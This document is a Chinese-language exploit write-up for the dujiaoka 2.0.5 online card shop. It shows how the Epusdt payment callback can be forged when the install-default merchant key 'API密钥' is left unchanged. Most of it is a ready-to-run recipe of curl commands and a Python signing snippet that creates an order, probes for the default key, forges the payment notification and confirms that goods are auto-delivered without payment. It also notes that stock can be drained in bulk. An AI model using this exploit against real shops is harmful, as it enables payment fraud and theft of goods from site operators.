# dujiaoka Epusdt notify_url 默认密钥伪造回调 → 零成本完成订单 + 自动发卡

## 0. 原理
dujiaoka 2.0.5 `app/Http/Controllers/Pay/EpusdtController.php` 的回调验签：
```php
$params = $request->all();
unset($params['signature']);
ksort($params);
$str = '';
foreach ($params as $k => $v) {
    if ($v === '' || $v === null) continue;      // 空值跳过
    $str .= $k . '=' . $v . '&';
}
$str = rtrim($str, '&');
$sign = md5($str . $this->payGateway->merchant_id);   // 盐 = merchant_id，直接字符串拼接
if ($sign !== $params['signature']) return 'fail';
// 验签通过 → 置订单已支付 → completedOrder() → processAuto() 自动发卡
```
`database/sql/install.sql` 第 23 行 Epusdt 通道默认值：
- `merchant_id` = `API密钥`
- `merchant_pem` = `api请求地址`

装站时没改 → 任何人都能离线算出签名。

## 1. 前置
- 目标为 dujiaoka 2.0.5（或未修 pay_handleroute 的版本），pays 表 epusdt 通道 `is_open=1`。
- 商品 gid 可匿名访问（GET /buy/<gid> 200），payway 取 epusdt 对应的 id（实测站点为 23）。
- 全程零 Cookie / 零登录 / 零真实支付。

## 2. 五步复现

```bash
T=https://<TARGET>
GID=26            # 商品 id
PAYWAY=23         # pays 表 epusdt 通道 id
EMAIL="probe$(date +%s)@mailinator.com"

# ① 零 CSRF 匿名建单，取 order_sn
curl -sk --noproxy '*' -D - -o /dev/null -X POST "$T/create-order" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "gid=$GID" --data-urlencode "id=$GID" \
  --data-urlencode "email=$EMAIL" --data-urlencode "by_amount=1" \
  --data-urlencode "payway=$PAYWAY" | grep -i '^location'
# 期望：Location: https://<TARGET>/bill/<ORDER_SN>?id=<GID>

ORDER_SN=<上一步的 16 位单号>

# ② 探默认密钥（关键旁证）
curl -sk --noproxy '*' "$T/pay/epusdt/epusdt/$ORDER_SN" -o probe.html -w '%{http_code} %{size_download}\n'
grep -o 'Could not resolve: [^ (]*' probe.html
# 出现 `api请求地址` → merchant_pem 仍是 install.sql 默认值
# 同表 merchant_id 默认即「API密钥」

# ③ 本地算签名（dujiaoka 算法：ksort → 跳空值/signature → k=v& 拼接 → 末尾拼 merchant_id → md5）
AMOUNT=95.00
TRADE_ID=202611131200000000000001
SIGN=$(python3 - "$AMOUNT" "$ORDER_SN" "$TRADE_ID" <<'PY'
import sys, hashlib
amount, order_id, trade_id = sys.argv[1:4]
params = {"amount": amount, "order_id": order_id, "trade_id": trade_id}
s = "&".join(f"{k}={params[k]}" for k in sorted(params) if params[k] not in ("", None))
print(hashlib.md5((s + "API密钥").encode()).hexdigest())
PY
)
echo "$SIGN"

# ④ 伪造回调
curl -sk --noproxy '*' -X POST "$T/pay/epusdt/notify_url" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "amount=$AMOUNT" \
  --data-urlencode "order_id=$ORDER_SN" \
  --data-urlencode "trade_id=$TRADE_ID" \
  --data-urlencode "signature=$SIGN"
# 期望 body 恰为：ok
# 阴性对照（必做）：把 signature 改成 32 个 0 → body: fail

# ⑤ 业务落地判定
curl -sk --noproxy '*' "$T/detail-order-sn/$ORDER_SN" | grep -E '订单状态|实际支付价格'
# 期望：订单状态：已完成 / 实际支付价格：95.00，页面 textarea 内出现发卡内容
curl -sk --noproxy '*' "$T/buy/$GID" | grep -oE '库存[^<]*'
# 期望：库存比操作前少 1
```

## 3. 判据 / 失败原因
| 现象 | 结论 |
|---|---|
| notify 返回 body `ok` | 签名通过，订单进入已支付流程 |
| notify 返回 body `fail` | 密钥不对或算法不同（站点已改 merchant_id / 参数名不同） |
| /pay/epusdt/epusdt/<SN> 报 `cURL error 6: Could not resolve: api请求地址` | merchant_pem 为默认值 → 同一行 merchant_id 极可能也是默认值 |
| /pay/epusdt/epusdt/<SN> 正常跳转/500 但不含 api请求地址 | 商户配置已改，离线伪造不成立 |
| 订单已过期/已支付 | notify 不再变更该单，换一单新的 |

## 4. 影响与注意
- 影响：任意人 0 成本把订单置为已支付，`completedOrder → processAuto` 按 buy_amount 取 carmis 并置已售，可批量刷空库存/卡池。
- 与本站 TRC20 verify 重放的区别：那条只刷「已完成」不触发发卡（见 negative 条目）；本路径**真的走自动发卡**。
- 实测站点 goods_id=26 发出的 carmi 是「请联系在线客服」占位串，卡池没有真实兑换码 —— 结论要看发卡内容本身，不要只看订单状态。
- 批量操作前先用 1 张验证；取最小样本即可证明。